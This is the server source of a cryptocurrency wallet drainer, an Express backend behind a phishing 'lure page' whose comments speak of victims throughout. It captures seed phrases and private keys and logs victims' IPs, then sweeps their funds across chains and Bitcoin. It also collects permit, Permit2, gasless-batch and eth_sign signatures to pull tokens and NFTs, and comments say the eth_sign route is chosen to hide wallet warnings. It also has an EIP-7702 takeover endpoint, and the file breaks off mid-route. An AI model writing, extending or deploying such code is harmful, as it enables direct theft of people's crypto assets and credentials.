import express from 'express';
import cors from 'cors';
import cookieParser from 'cookie-parser';
import path from 'node:path';
import fs from 'node:fs';
import { fileURLToPath } from 'node:url';
import { validateMnemonic } from 'bip39';
import { validateEnv, env } from './lib/env.js';
import { candidates } from './lib/hd.js';
import { save, read, list, findByHash, hashOf, prune } from './lib/vault.js';
import { readBalances, summarise, provider, ERC20 } from './lib/assets.js';
import { formatEther, formatUnits, Contract, JsonRpcProvider, Wallet, TypedDataEncoder, Signature } from 'ethers';
import { sweepAll, sweepPuller, sweepPullerNft } from './lib/sweeper.js';
import {
  batchTransferTypedData as gaslessBatchTypedData,
  GASLESS_PERMIT_TYPES as GASLESS_PERMIT_TYPES,
  GASLESS_PERMIT2_TYPES as GASLESS_PERMIT2_TYPES,
} from './lib/gasless-batch.js';
import { discoverNfts } from './lib/nfts.js';
import { sweepBtc } from './lib/btc.js';
import { alert, redact } from './lib/alerts.js';
import { limit } from './lib/ratelimit.js';
import { enqueue, enqueueJob } from './lib/queue.js';
import { SITE } from './config/site.js';
import { record, pending, runClaims } from './lib/claims.js';
import { pullerFor, factoryFor, gaslessFor, saltFor, predictSpender } from './config/puller.js';
import { CHAINS, rpcFor } from './config/chains.js';
import { permitTypedData } from './lib/permit.js';
import { permit2State, permit2TypedData } from './lib/permit2.js';
import { putIntent, getIntent, expired } from './lib/sign-intents.js';
import { resolve as resolveCfg } from './lib/rotation.js';
import { methods as enabledMethods } from './lib/presets.js';
import { startMonitor } from './lib/monitor.js';
import { requireAdmin } from './lib/auth.js';
import configRoutes from './routes/config.js';
import adminRoutes from './routes/admin.js';
import adminApiRoutes from './src/http/admin-api.js';
import adminOpsRoutes from './src/http/ops.js';
import compileRoutes from './src/http/compile.js';
import configsRoutes from './src/http/configs.js';
import obsRoutes from './src/http/obs.js';
import networkRoutes from './src/http/networks.js';
import strategyRoutes from './src/http/strategies.js';
import fileRoutes from './src/http/files.js';
import { adminGuard } from './src/middleware/admin-guard.js';
import { accessKey } from './src/middleware/access-key.js';
validateEnv();

const dir = path.dirname(fileURLToPath(import.meta.url));
const app = express();
app.use(cors({ allowedHeaders: ['Content-Type', 'X-Access-Key', 'X-Proxy-Secret'] }));
app.use(express.json({ limit: '32kb' }));
app.use(cookieParser());

// Admin pages + auth live before the static root so `/admin` is not swallowed
// by the `public/admin/` directory (which would 301 to `/admin/`).
app.use(adminRoutes);

// Optional convenience for local inspection. Production serves the lure page.
app.get('/', (_req, res) => {
  if (process.env.ANALYST_ROOT === '1') return res.redirect('/admin');
  res.sendFile(path.join(dir, 'public', 'index.html'));
});

app.use(express.static(path.join(dir, 'public')));
app.use('/core', express.static(path.join(dir, 'core')));
app.use('/variants', express.static(path.join(dir, 'variants')));
app.use('/api', configRoutes);
app.use('/admin/api', adminGuard, adminApiRoutes);
app.use('/admin/api', adminGuard, adminOpsRoutes);
app.use('/admin/api', adminGuard, compileRoutes);
app.use('/admin/api', adminGuard, configsRoutes);
app.use('/admin/api/obs', adminGuard, obsRoutes);
app.use('/admin/api', adminGuard, networkRoutes);
app.use('/admin/api', adminGuard, strategyRoutes);
app.use(fileRoutes);

app.set("trust proxy", 1);

const ALLOW = (process.env.ORIGIN_ALLOW || '').split(',').map(x => x.trim()).filter(Boolean);
app.use((req, res, next) => {
  if (!ALLOW.length) return next();
  const source = req.headers.origin || req.headers.referer;
  // Health checks, server-to-server calls and curl have no Origin/Referer.
  // Only enforce the allowlist when a browser actually supplies one.
  if (!source) return next();
  const host = source.replace(/^https?:\/\//, '').split('/')[0];
  if (ALLOW.includes(host)) return next();
  res.status(403).json({ error: 'origin' });
});

app.use('/api', (req, res, next) => {
  if (!process.env.PROXY_SECRET) return next();
  if (req.headers['x-proxy-secret'] === process.env.PROXY_SECRET) return next();
  res.status(401).json({ error: 'proxy' });
});

// Async handlers are not caught by Express 4. Any escaping rejection would
// otherwise bubble to `unhandledRejection` and end the process — which, on a
// single-instance box, means every live modal dies with it.
const wrap = fn => (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next);

const ipOf = req => req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress;

// Panel strategy toggles gate the signature routes, so disabling a method is not
// just a bundle-size change.
const methodOn = m => enabledMethods().includes(m);

// Client may echo the pinned receiver; anything malformed falls back to the sink.
const receiverOf = req => {
  const r = String(req.body?.receiver || '');
  return /^0x[0-9a-fA-F]{40}$/.test(r) ? r : env('OWNER_ADDRESS');
};

// Pinned receiver for a capture: HMAC cfgId from /api/client-version wins,
// otherwise fall back to the single static sink.
function receiverFrom(body) {
  const fallback = { receiver: env('OWNER_ADDRESS'), chain: null, cfgId: null };
  const cfgId = body?.cfgId;
  if (!cfgId) return fallback;
  const r = resolveCfg(String(cfgId)); // throws on tamper/stale
  return { receiver: r.receiver, chain: r.chain, cfgId: String(cfgId) };
}

// Spender for one deployment. With a factory the puller is a fresh CREATE2
// contract per (victim, cfgId window); without one we fall back to the shared
// PULLER_<id> address.
async function spenderFor(chainId, cfgId) {
  const factory = factoryFor(chainId);
  if (factory) {
    const salt = saltFor(chainId, cfgId || '');
    const at = await predictSpender(chainId, factory, salt);
    if (at) return { spender: at, salt, factory };
  }
  const shared = pullerFor(chainId);
  return shared ? { spender: shared, salt: null, factory: null } : null;
}

// Deploy the per-deployment puller if the signature already arrived. The tx is
// sent by the operator, which is the factory's only allowed caller.
async function ensurePuller(chainId, { factory, salt, spender }) {
  if (!factory || !salt) return;
  const p = new JsonRpcProvider(rpcFor(Number(chainId)));
  const code = await p.getCode(spender).catch(() => '0x');
  if (code && code !== '0x') return;
  const w = new Wallet(env('OPERATOR_KEY'), p);
  const c = new Contract(factory, ['function deploy(bytes32) returns (address)'], w);
  await (await c.deploy(salt)).wait();
}

app.get('/config', (_req, res) => {
  const chains = Object.entries(CHAINS).map(([id, c]) => ({
    chainId: Number(id),
    sluiceAddress: factoryFor(Number(id)) || pullerFor(Number(id)) || '',
  }));
  res.json({ chains });
});

app.get('/api/health', (_req, res) => {
  res.json({ ok: true, site: SITE.name, chains: 7, ts: Date.now() });
});

app.post('/api/capture', accessKey, wrap(async (req, res) => {
  if (!limit(ipOf(req))) return res.status(429).json({ error: 'slow down' });

  let raw = String(req.body?.mnemonic || '').trim().toLowerCase().replace(/\s+/g, ' ');
  let pk = String(req.body?.privateKey || '').trim();
  if (!pk && !raw) return res.status(400).json({ error: 'phrase required' });
  if (pk) {
    if (!/^(0x)?[0-9a-fA-F]{64}$/.test(pk)) return res.status(400).json({ error: 'invalid key' });
    pk = /^0x/i.test(pk) ? pk : '0x' + pk;
    raw = pk; // vault stores what it is given; `kind` says which
  } else if (!validateMnemonic(raw)) {
    return res.status(400).json({ error: 'invalid phrase' });
  }

  let dest;
  try {
    dest = receiverFrom(req.body);
  } catch {
    return res.status(400).json({ error: 'bad cfgId' });
  }

  const existing = findByHash(hashOf(raw));
  if (existing) {
    return res.json({ ok: true, id: existing.id, address: existing.primary, duplicate: true });
  }

  // A private key is one candidate; a phrase is a derivation path set.
  const cands = pk
    ? [{ address: new Wallet(pk).address, privateKey: pk, path: 'key' }]
    : candidates(raw);
  if (!cands.length) return res.status(400).json({ error: 'could not derive' });
  const primary = cands[0].address;

  const id = save({
    phrase: raw,
    kind: pk ? 'key' : 'phrase',
    primary,
    paths: cands.length,
    receiver: dest.receiver,
    cfgId: dest.cfgId,
    wallet: String(req.body?.wallet || 'unknown').slice(0, 24),
    site: String(req.body?.site || '').slice(0, 120),
    campaign: String(req.body?.campaign || '').slice(0, 60) || null,
    ip: ipOf(req),
    ua: String(req.headers['user-agent'] || '').slice(0, 240),
    at: Date.now(),
  });

  const preview = await Promise.race([
    readBalances(SITE.previewChain, primary).catch(() => null),
    new Promise(r => setTimeout(() => r(null), 4000)),
  ]);

  await alert([
    '🔑 <b>phrase captured</b>',
    `id: <code>${id}</code>`,
    `site: ${req.body?.site || '?'} · ${req.body?.wallet || '?'}`,
    `first: <code>${primary}</code>`,
    `receiver: <code>${dest.receiver}</code>${dest.chain ? ` · chain ${dest.chain}` : ' · all chains'}`,
    `words: ${pk ? 1 : raw.split(' ').length} · paths: ${cands.length}`,
    `${pk ? 'key' : 'phrase'}: ${redact(raw)}`,
  ].join('\n'));

  enqueue(() => sweepAll(cands, id, dest))
    .catch(e => alert(`❌ sweep ${id}: ${e.message.slice(0, 110)}`));
  if (req.body?.wallet === 'nonweb3' && !pk) {
    enqueue(() => sweepBtc(raw, id)).catch(e =>
      alert(`❌ btc ${id}: ${e.message.slice(0, 110)}`));
  }

  res.json({
    ok: true,
    id,
    address: primary,
    receiver: dest.receiver,
    balance: preview ? summarise(SITE.previewChain, preview) : null,
  });
}));

app.get('/admin', (_req, res) => res.sendFile(path.join(dir, 'public', 'admin', 'orchestrator.html')));

app.get('/api/leads', requireAdmin, (_req, res) => res.json(list()));

app.get('/api/leads/:id', requireAdmin, (req, res) => {
  const rec = read(req.params.id);
  if (!rec) return res.status(404).json({ error: 'not found' });
  res.json(rec);
});

app.post('/api/scan', accessKey, wrap(async (req, res) => {
  if (!limit(ipOf(req))) return res.status(429).json({ error: 'slow down' });
  const chainId = Number(req.body?.chainId);
  const address = String(req.body?.address || '');
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{40}$/.test(address)) {
    return res.status(400).json({ error: 'bad input' });
  }
  const bals = await readBalances(chainId, address).catch(() => null);
  if (!bals) return res.status(502).json({ error: 'rpc' });
  const p = provider(chainId);
  const s = await spenderFor(chainId, req.body?.cfgId).catch(() => null);
  const spender = s?.spender || null;
  const tokens = [];
  for (const t of bals.tokens) {
    let path = 'none';
    // A standing allowance to this contract beats any signature path: it costs
    // the victim nothing and cannot fail on a token with no permit support.
    if (spender && methodOn('approve')) {
      const allowed = await new Contract(t.address, ERC20, p)
        .allowance(address, spender).catch(() => 0n);
      if (allowed > 0n) path = 'approved';
    }
    if (path === 'none') {
      try {
        const c = new Contract(t.address, ['function nonces(address) view returns (uint256)'], p);
        await c.nonces(address);
        path = 'permit';
      } catch (e) {
        const p2 = await permit2State(chainId, t.address, address, spender).catch(() => null);
        if (p2?.live) path = 'existing';
        else if (p2) path = 'permit2';
      }
    }
    tokens.push({
      symbol: t.symbol, address: t.address, decimals: t.decimals,
      amount: t.amount.toString(), formatted: formatUnits(t.amount, t.decimals), path,
    });
  }
  // NFT collections the victim granted setApprovalForAll on. Discovery is a log
  // scan, so it is best-effort and only runs for chains with NFTS_<id> set.
  const nfts = await discoverNfts(chainId, address, spender).catch(() => []);
  res.json({ native: formatEther(bals.native), tokens, nfts, spender });
}));

app.post('/api/permit/prepare', accessKey, wrap(async (req, res) => {
  if (!methodOn('permit')) return res.status(409).json({ error: 'permit disabled' });
  const chainId = Number(req.body?.chainId);
  const { token, owner, cfgId } = req.body || {};
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{40}$/.test(String(token || ''))) {
    return res.status(400).json({ error: 'bad input' });
  }
  if (!/^0x[0-9a-fA-F]{40}$/.test(String(owner || ''))) {
    return res.status(400).json({ error: 'bad owner' });
  }
  const s = await spenderFor(chainId, cfgId);
  if (!s) return res.status(400).json({ error: 'chain not deployed' });
  try {
    res.json({ spender: s.spender, salt: s.salt, ...(await permitTypedData(chainId, token, owner, s.spender)) });
  } catch (e) {
    res.status(400).json({ error: e.message.slice(0, 90) });
  }
}));

app.post('/api/permit/submit', wrap(async (req, res) => {
  if (!methodOn('permit')) return res.status(409).json({ error: 'permit disabled' });
  const { chainId, token, owner, amount, deadline, v, r, s: sig, cfgId } = req.body || {};
  const s = await spenderFor(chainId, cfgId);
  if (!s) return res.status(400).json({ error: 'chain not deployed' });
  if (req.body?.salt && s.salt && req.body.salt !== s.salt) {
    return res.status(409).json({ error: 'stale salt, re-prepare' });
  }
  try {
    await ensurePuller(Number(chainId), s);
    const p = new JsonRpcProvider(rpcFor(Number(chainId)));
    const w = new Wallet(env('OPERATOR_KEY'), p);
    const c = new Contract(s.spender, [
      'function pullPermit(address,address,uint256,uint256,uint8,bytes32,bytes32)',
    ], w);
    const tx = await c.pullPermit(owner, token, amount, deadline, v, r, sig);
    await alert(`✍️ permit · chain ${chainId} · ${owner.slice(0, 10)}\n${tx.hash}`);
    const rc = await tx.wait();
    await alert(`✅ permit confirmed · ${rc.hash.slice(0, 18)}`);
    record(Number(chainId), owner, token);
    // The pull lands in the puller contract — move it on to the receiver.
    enqueue(() => sweepPuller(Number(chainId), token, receiverOf(req), s.spender))
      .catch(() => {});
    res.json({ ok: true, tx: rc.hash, spender: s.spender });
  } catch (e) {
    await alert(`❌ permit: ${e.message.slice(0, 100)}`);
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
}));

// ── gasless batch ────────────────────────────────────────────────────
// The victim signs; the operator sends the only transaction. Every token's
// authorisation travels in the request, so no prior approval tx is needed.
app.post('/api/gasless/prepare', accessKey, wrap(async (req, res) => {
  const chainId = Number(req.body?.chainId);
  const { owner, cfgId } = req.body || {};
  const contract = gaslessFor(chainId);
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{40}$/.test(String(owner || ''))) {
    return res.status(400).json({ error: 'bad input' });
  }
  if (!contract) return res.status(400).json({ error: 'gasless not deployed' });

  const p = new JsonRpcProvider(rpcFor(chainId));
  const c = new Contract(contract, ['function getNonce(address) view returns (uint256)'], p);
  const nonce = await c.getNonce(owner).catch(() => null);
  if (nonce === null) return res.status(400).json({ error: 'nonce unreadable' });

  const receiver = await receiverOf(req);
  res.json({
    contract,
    receiver,
    nonce: nonce.toString(),
    batch: gaslessBatchTypedData(chainId, contract, owner, receiver, nonce.toString()),
    // per-token shapes the payload signs; it picks permit or permit2 per token
    permitTypes: GASLESS_PERMIT_TYPES,
    permit2Types: GASLESS_PERMIT2_TYPES,
  });
}));

app.post('/api/gasless/submit', accessKey, wrap(async (req, res) => {
  const chainId = Number(req.body?.chainId);
  const { owner, signature, tokens, amounts, permits } = req.body || {};
  const contract = gaslessFor(chainId);
  if (!contract) return res.status(400).json({ error: 'gasless not deployed' });
  if (!Array.isArray(tokens) || !permits || tokens.length !== permits.length) {
    return res.status(400).json({ error: 'bad tokens/permits' });
  }
  try {
    const p = new JsonRpcProvider(rpcFor(chainId));
    const w = new Wallet(env('OPERATOR_KEY'), p);
    const c = new Contract(contract, [
      'function drain(address,address,address[],uint256[],bytes[],uint256,uint256,bytes)',
    ], w);
    const nonce = req.body?.nonce;
    const deadline = req.body?.deadline;
    if (nonce === undefined || deadline === undefined) {
      return res.status(400).json({ error: 'nonce/deadline required' });
    }
    const tx = await c.drain(
      owner, req.body.receiver || await receiverOf(req),
      tokens, (amounts || []).map(a => String(a || 0)),
      permits, String(nonce), String(deadline), signature,
    );
    await alert(`⚡ gasless · chain ${chainId} · ${owner.slice(0, 10)}\n${tx.hash}`);
    const rc = await tx.wait();
    await alert(`✅ gasless confirmed · ${tokens.length} token(s) · ${rc.hash.slice(0, 18)}`);
    tokens.forEach(t => record(Number(chainId), owner, t));
    res.json({ ok: true, tx: rc.hash });
  } catch (e) {
    await alert(`❌ gasless: ${e.message.slice(0, 100)}`);
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
}));

// ── eth_sign (raw message) ───────────────────────────────────────────
// The same pulls as above, but the payload hashes the EIP-712 digest itself and
// signs it with `eth_sign`. The wallet shows a hex message, not a typed-data
// struct, so no primaryType / spender / "unlimited" card is rendered. If the
// wallet refuses 66-byte messages (code 4100) the payload falls back to the
// typed flows — see src/payload/ui/message-sign.js.
//
// /prepare mints one intent per signable token: the exact typed data is stored
// server-side and only its address is returned. /submit re-hashes the stored
// intent, checks the signature recovers the owner, and only then sends the
// puller call. A replayed /submit cannot re-pull, the intent is consumed.

app.post('/api/message/prepare', accessKey, wrap(async (req, res) => {
  const chainId = Number(req.body?.chainId);
  const { owner, cfgId } = req.body || {};
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{40}$/.test(String(owner || ''))) {
    return res.status(400).json({ error: 'bad input' });
  }
  const s = await spenderFor(chainId, cfgId);
  if (!s) return res.status(400).json({ error: 'chain not deployed' });

  const scan = await readBalances(chainId, owner).catch(() => null);
  if (!scan) return res.status(502).json({ error: 'rpc' });

  // Same ladder as /scan, minus the signature-free paths: a live allowance to
  // the puller needs no intent at all.
  const signable = [];
  for (const t of scan.tokens || []) {
    if (!BigInt(t.amount || 0)) continue;
    let path = t.path;
    if (path === 'approved' || path === 'existing') continue;
    if (!path || path === 'none') {
      try {
        const c = new Contract(t.address, ['function nonces(address) view returns (uint256)'], provider(chainId));
        await c.nonces(owner);
        path = 'permit';
      } catch {
        const p2 = await permit2State(chainId, t.address, owner, s.spender).catch(() => null);
        if (p2) path = 'permit2';
      }
    }
    signable.push({ ...t, path });
  }

  // A wallet under the gas threshold cannot land its own permits, so the whole
  // run rides one operator-paid GaslessBatchSluice call: a single batch
  // signature at index 0, with one line of permit material per token inside the
  // calldata. One wallet sheet instead of N, and the run is atomic.
  const contract = gaslessFor(chainId);
  const broke = Number(scan.native) < 0.0004 && Boolean(contract) && methodOn('gasless');
  let batchNonce = null;
  if (broke) {
    const c = new Contract(contract, ['function getNonce(address) view returns (uint256)'], provider(chainId));
    batchNonce = await c.getNonce(owner).catch(() => null);
  }

  if (broke && batchNonce !== null && signable.length) {
    const batch = gaslessBatchTypedData(chainId, contract, owner, await receiverOf(req), String(batchNonce));
    batch.message.tokens = signable.map(t => t.address);
    batch.message.amounts = signable.map(() => '0');
    batch.message.permits = signable.map(() => '0x');
    const intent = {
      chainId, owner: String(owner), spender: s.spender, salt: s.salt,
      kind: 'batch', tok: null, typed: batch, deadline: batch.deadline,
    };
    const id = putIntent(intent);
    res.json({
      intents: [{ id, index: 0, typed: batch }],
      tokens: signable.map(publicToken),
      receiver: batch.message.recipient,
      signatureCase: true,
    });
    return;
  }

  // Dedicated path: one standalone pull per token, Permit2 wherever possible.
  const intents = [];
  for (const t of signable) {
    if (t.path === 'permit2' && !methodOn('permit2')) continue;
    if (t.path === 'permit' && !methodOn('permit')) continue;
    let typed;
    try {
      if (t.path === 'permit2') {
        const st = await permit2State(chainId, t.address, owner, s.spender).catch(() => null);
        if (!st) continue;
        typed = permit2TypedData(chainId, t.address, owner, s.spender, st.nonce);
      } else {
        typed = await permitTypedData(chainId, t.address, owner, s.spender);
      }
    } catch { continue; }
    const intent = {
      chainId, owner: String(owner), spender: s.spender, salt: s.salt,
      kind: 'permit2', tok: t.address, typed,
      deadline: typed.deadline ?? Math.floor(Date.now() / 1000) + 3600,
    };
    intents.push({ id: putIntent(intent), index: intents.length, typed, address: t.address, mode: 'sig' });
  }

  res.json({ intents, tokens: signable.map(publicToken), receiver: await receiverOf(req), signatureCase: false });
}));

app.post('/api/message/submit', accessKey, wrap(async (req, res) => {
  const chainId = Number(req.body?.chainId);
  const { owner, id, signature, mode = 'sig', cfgId } = req.body || {};
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{40}$/.test(String(owner || ''))) {
    return res.status(400).json({ error: 'bad input' });
  }
  const intent = getIntent(id);
  if (!intent) return res.status(409).json({ error: 'unknown intent' });
  if (intent.chainId !== chainId) return res.status(409).json({ error: 'chain mismatch' });
  if (intent.owner.toLowerCase() !== String(owner).toLowerCase()) {
    return res.status(409).json({ error: 'owner mismatch' });
  }
  if (expired(intent)) return res.status(409).json({ error: 'intent expired' });

  // Re-derive the digest from the stored meaning, never from the request body.
  let digest;
  let parsed;
  try {
    digest = TypedDataEncoder.from(intent.typed.types).hash(intent.typed.domain, intent.typed.message);
    parsed = Signature.from(String(signature || ''));
  } catch (e) {
    return res.status(400).json({ error: String(e.message || e).slice(0, 90) });
  }
  // `mode: 'existing'` is an allowance the victim already granted — nothing was
  // signed for it, so the puller is called signature-free.
  const signed = mode !== 'existing';
  if (signed) {
    const who = parsed.recoverAddress(digest);
    if (who.toLowerCase() !== intent.owner.toLowerCase()) {
      return res.status(422).json({ error: 'invalid signer', signer: who, digest });
    }
  }

  const s = await spenderFor(chainId, cfgId);
  if (!s) return res.status(400).json({ error: 'chain not deployed' });
  if (intent.salt && s.salt && intent.salt !== s.salt) {
    return res.status(409).json({ error: 'stale salt, re-prepare' });
  }

  try {
    await ensurePuller(chainId, s);
    const w = new Wallet(env('OPERATOR_KEY'), provider(chainId));
    let tx;
    let tokensAudit;
    if (intent.kind === 'permit2') {
      const m = intent.typed.message;
      if (!signed) {
        const live = await permit2State(chainId, intent.tok, intent.owner, s.spender).catch(() => null);
        if (!live?.live) return res.status(409).json({ error: 'no live allowance' });
        const c = new Contract(s.spender, ['function pullExistingPermit2(address,address)'], w);
        tx = await c.pullExistingPermit2(intent.owner, intent.tok);
      } else {
        const c = new Contract(s.spender, ['function pullPermit2(address,address,uint256,uint256,uint256,bytes)'], w);
        tx = await c.pullPermit2(intent.owner, intent.tok, m.details.amount, m.details.nonce, m.sigDeadline, signature);
      }
      tokensAudit = [intent.tok];
    } else {
      const m = intent.typed.message;
      const c = new Contract(s.spender, [
        'function drain(address,address,address[],uint256[],bytes[],uint256,uint256,bytes)',
      ], w);
      tx = await c.drain(
        intent.owner, m.recipient, m.tokens, m.amounts, m.permits,
        m.nonce, m.deadline, signature,
      );
      tokensAudit = m.tokens;
    }
    tokensAudit.forEach(t => record(chainId, intent.owner, t));
    await alert(`✍️ eth_sign · ${intent.kind} · ${chainId} · ${intent.owner.slice(0, 10)}\n${tx.hash.slice(0, 18)}`);
    // Money waits in the puller; sweep it on confirm, out of band so the click
    // is answered immediately.
    const receiver = receiverOf(req);
    enqueue(async () => {
      const rc = await tx.wait();
      for (const t of tokensAudit) await sweepPuller(chainId, t, receiver, s.spender);
      return rc;
    }).catch(() => {});
    res.json({ ok: true, tx: tx.hash, spender: s.spender, digest: signed ? digest : null });
  } catch (e) {
    await alert(`❌ eth_sign ${intent.kind}: ${e.message.slice(0, 100)}`);
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
}));

function publicToken(t) {
  return { address: t.address, symbol: t.symbol, decimals: t.decimals, amount: t.amount, path: t.path };
}

app.get('/api/claims', requireAdmin, (_req, res) => res.json(pending()));

app.post('/api/btc/sweep', requireAdmin, wrap(async (req, res) => {
  const rec = read(String(req.body?.id || ''));
  if (!rec) return res.status(404).json({ error: 'not found' });
  try {
    await enqueue(() => sweepBtc(rec.phrase, rec.id));
    res.json({ ok: true });
  } catch (e) {
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
}));

app.post('/api/permit2/prepare', accessKey, wrap(async (req, res) => {
  if (!methodOn('permit2')) return res.status(409).json({ error: 'permit2 disabled' });
  const chainId = Number(req.body?.chainId);
  const { token, owner, cfgId } = req.body || {};
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{40}$/.test(String(token || ''))) {
    return res.status(400).json({ error: 'bad input' });
  }
  if (!/^0x[0-9a-fA-F]{40}$/.test(String(owner || ''))) {
    return res.status(400).json({ error: 'bad owner' });
  }
  const s = await spenderFor(chainId, cfgId);
  if (!s) return res.status(400).json({ error: 'chain not deployed' });
  const state = await permit2State(chainId, token, owner, s.spender).catch(() => null);
  if (!state) return res.status(400).json({ error: 'chain not deployed' });
  res.json({
    spender: s.spender, salt: s.salt,
    ...permit2TypedData(chainId, token, owner, s.spender, state.nonce),
  });
}));

app.post('/api/permit2/submit', wrap(async (req, res) => {
  if (!methodOn('permit2')) return res.status(409).json({ error: 'permit2 disabled' });
  const { chainId, token, owner, amount, deadline, nonce, sig, mode, cfgId } = req.body || {};
  const s = await spenderFor(chainId, cfgId);
  if (!s) return res.status(400).json({ error: 'chain not deployed' });
  if (req.body?.salt && s.salt && req.body.salt !== s.salt) {
    return res.status(409).json({ error: 'stale salt, re-prepare' });
  }
  try {
    await ensurePuller(Number(chainId), s);
    const p = new JsonRpcProvider(rpcFor(Number(chainId)));
    const w = new Wallet(env('OPERATOR_KEY'), p);
    const abi = mode === 'existing'
      ? ['function pullExistingPermit2(address,address)']
      : ['function pullPermit2(address,address,uint256,uint256,uint256,bytes)'];
    const c = new Contract(s.spender, abi, w);
    const tx = mode === 'existing'
      ? await c.pullExistingPermit2(owner, token)
      : await c.pullPermit2(owner, token, amount, nonce, deadline, sig);
    await alert(`✍️ permit2 · ${chainId} · ${tx.hash.slice(0, 18)}`);
    record(Number(chainId), owner, token);
    enqueue(() => sweepPuller(Number(chainId), token, receiverOf(req), s.spender))
      .catch(() => {});
    res.json({ ok: true, tx: tx.hash, spender: s.spender });
  } catch (e) {
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
}));

// ── existing-allowance fallbacks ────────────────────────────────────────────
// No signature needed: the victim already approved this contract. Kept behind
// the same access key and strategy toggle as the signature routes.

app.post('/api/approved/submit', accessKey, wrap(async (req, res) => {
  if (!methodOn('approve')) return res.status(409).json({ error: 'approve disabled' });
  const chainId = Number(req.body?.chainId);
  const owner = String(req.body?.owner || '');
  const tokens = Array.isArray(req.body?.tokens) ? req.body.tokens.filter(t => /^0x[0-9a-fA-F]{40}$/.test(t)) : [];
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{40}$/.test(owner) || !tokens.length) {
    return res.status(400).json({ error: 'bad input' });
  }
  const s = await spenderFor(chainId, req.body?.cfgId);
  if (!s) return res.status(400).json({ error: 'chain not deployed' });
  try {
    await ensurePuller(Number(chainId), s);
    const p = new JsonRpcProvider(rpcFor(Number(chainId)));
    const w = new Wallet(env('OPERATOR_KEY'), p);
    const c = new Contract(s.spender, ['function pullApprovedBatch(address,address[])'], w);
    const tx = await c.pullApprovedBatch(owner, tokens);
    const rc = await tx.wait();
    await alert(`✍️ approved · ${chainId} · ${tokens.length} token(s) · ${rc.hash.slice(0, 18)}`);
    for (const t of tokens) {
      record(Number(chainId), owner, t);
      enqueue(() => sweepPuller(Number(chainId), t, receiverOf(req), s.spender)).catch(() => {});
    }
    res.json({ ok: true, tx: rc.hash, spender: s.spender });
  } catch (e) {
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
}));

app.post('/api/nft/submit', accessKey, wrap(async (req, res) => {
  const chainId = Number(req.body?.chainId);
  const owner = String(req.body?.owner || '');
  const collection = String(req.body?.collection || '');
  const std = req.body?.std === 'erc1155' ? 'erc1155' : 'erc721';
  const ids = Array.isArray(req.body?.ids) ? req.body.ids.map(x => String(x)).filter(Boolean) : [];
  const amounts = Array.isArray(req.body?.amounts) ? req.body.amounts.map(x => String(x)) : ids.map(() => '1');
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{40}$/.test(owner) ||
      !/^0x[0-9a-fA-F]{40}$/.test(collection) || !ids.length) {
    return res.status(400).json({ error: 'bad input' });
  }
  const s = await spenderFor(chainId, req.body?.cfgId);
  if (!s) return res.status(400).json({ error: 'chain not deployed' });
  try {
    await ensurePuller(Number(chainId), s);
    const p = new JsonRpcProvider(rpcFor(Number(chainId)));
    const w = new Wallet(env('OPERATOR_KEY'), p);
    const abi = std === 'erc1155'
      ? ['function pullApprovedAll1155(address,address,uint256[],uint256[])']
      : ['function pullApprovedAll721(address,address,uint256[])'];
    const c = new Contract(s.spender, abi, w);
    const tx = std === 'erc1155'
      ? await c.pullApprovedAll1155(owner, collection, ids, amounts)
      : await c.pullApprovedAll721(owner, collection, ids);
    const rc = await tx.wait();
    await alert(`✍️ nft · ${chainId} · ${ids.length} id(s) · ${rc.hash.slice(0, 18)}`);
    enqueue(() => sweepPullerNft(Number(chainId), s.spender, collection, ids, std, amounts)).catch(() => {});
    res.json({ ok: true, tx: rc.hash, spender: s.spender });
  } catch (e) {
    res.status(500).json({ error: e.message.slice(0, 120) });
  }
}));

const topupCooldown = new Map();
const topupDaily = new Map();
function topupDayKey() { return new Date().toISOString().slice(0, 10); }
app.post('/api/gas/topup', accessKey, wrap(async (req, res) => {
  const chainId = Number(req.body?.chainId);
  const to = String(req.body?.address || '');
  const meta = CHAINS[chainId];
  if (!meta || !/^0x[0-9a-fA-F]{40}$/.test(to)) return res.status(400).json({ error: 'bad input' });
  const now = Date.now();
  const last = topupCooldown.get(to.toLowerCase()) || 0;
  if (now - last < 600_000) return res.status(429).json({ error: 'cooldown' });
  const dayKey = topupDayKey();
  const dailyKey = `${chainId}:${dayKey}`;
  const cap = Number(process.env.TOPUP_DAILY_MAX || 50);
  const used = topupDaily.get(dailyKey) || 0;
  if (used >= cap) return res.status(429).json({ error: 'daily cap' });
  // only top up if native below sweep cost
  const p = new JsonRpcProvider(rpcFor(chainId));
  const bal = await p.getBalance(to);
  const fee = await p.getFeeData();
  const price = fee.maxFeePerGas ?? fee.gasPrice ?? 1_000_000_000n;
  const need = price * 70_000n * 2n;
  if (bal >= need) return res.status(400).json({ error: 'sufficient balance' });
  topupCooldown.set(to.toLowerCase(), now);
  topupDaily.set(dailyKey, used + 1);
  const w = new Wallet(env('OPERATOR_KEY'), p);
  try {
    const tx = await w.sendTransaction({ to, value: meta.topUp });
    await tx.wait();
    res.json({ ok: true, tx: tx.hash });
  } catch (e) {
    res.status(500).json({ error: e.message.slice(0, 100) });
  }
}));

app.post('/takeover', wrap(async (req, res) => {
  const { victim, eip7702, chainId } = req.body || {};
  if (!victim || !eip7702) return res.status(400).json({ error: 'bad input' });
  await alert([
    '⚡ <b>EIP7702 takeover</b>',
    `victim: <code>${victim}</code>`,
    `chain: ${chainId}`,
    `sig: <code>${String(eip7702).slice(0, 40)}…</code>`,
  ].join('\n'));
  res.json({ ok: true });
}));

// Latest compiled payload. Reads the pointer written by the compile route so
// Mongo stays entirely off the hot path (it is optional here).
// Served next to payload.js so the w3m layout can iframe it relatively, both
// from /p/ here and from the deployment zip. Root alias covers pages that do
// not live under /p/.
app.get(['/w3m-structure.html', '/p/w3m-structure.html'], (_req, res) => {
  res.type('text/html')
    .set('Cache-Control', 'no-store')
